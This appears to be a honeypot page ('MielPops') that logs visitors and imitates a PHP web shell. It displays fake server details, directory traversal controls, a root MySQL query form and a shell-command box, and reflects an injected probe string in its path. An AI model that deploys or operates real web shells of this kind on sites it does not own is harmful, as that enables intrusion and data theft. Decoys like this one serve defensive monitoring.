<?php
require_once(__DIR__ . '/../../../../../MielPops_inc/config.php');
require_once(__DIR__ . '/../../../../../MielPops_inc/functions.php');
insert_log();
?>
<!DOCTYPE html> <html lang=en-US><!--
MielPops!
-->
<b>Server Information:</b><br />
<i>
Operating System: linux server1.super770.website 3.10.0-1160.114.2.el7.x86_64 #1 SMP Wed Mar 20 15:54:52 UTC 2024 x86_64<br />
PHP Version: 7.3.33<br />
<a href="?phpinfo=true">View phpinfo</a>
</i>
<br />
<br />
<b>Directory Traversal</b><br />
<a href="?d=/sites/abeille-miel.fr/www/api/v1/config/admin/%27%22%3E%3C25490%3E/"><b>Go to current working directory</b></a> <br />
<a href="?d=\"><b>Go to root directory</b></a> <br />
<b>Go to any directory:</b> <form action="" method="GET"><input type="text" name="d" value="/sites/abeille-miel.fr/www/api/v1/config/admin/%27%22%3E%3C25490%3E/" /><input type="submit" value="Go" /></form>



<hr>Execute MySQL Query:
<form action="" METHOD="GET" >
<table>
<tr><td>host</td><td><input type="text" name="host"value="localhost"> </td></tr>
<tr><td>user</td><td><input type="text" name="usr" value="root"> </td></tr>
<tr><td>password</td><td><input type="text" name="passwd"> </td></tr>
<tr><td>database</td><td><input type="text" name="db"> </td></tr>
<tr><td valign="top">query</td><td><textarea name="mquery" rows="6" cols="65"></textarea> </td></tr>
<tr><td colspan="2"><input type="submit" value="execute"></td></tr>
</table>
</form>
<hr>
<pre><form action="" METHOD="GET" >Execute Shell Command (safe mode is off): <input type="text" name="c"><input type="submit" value="Go"></form> 
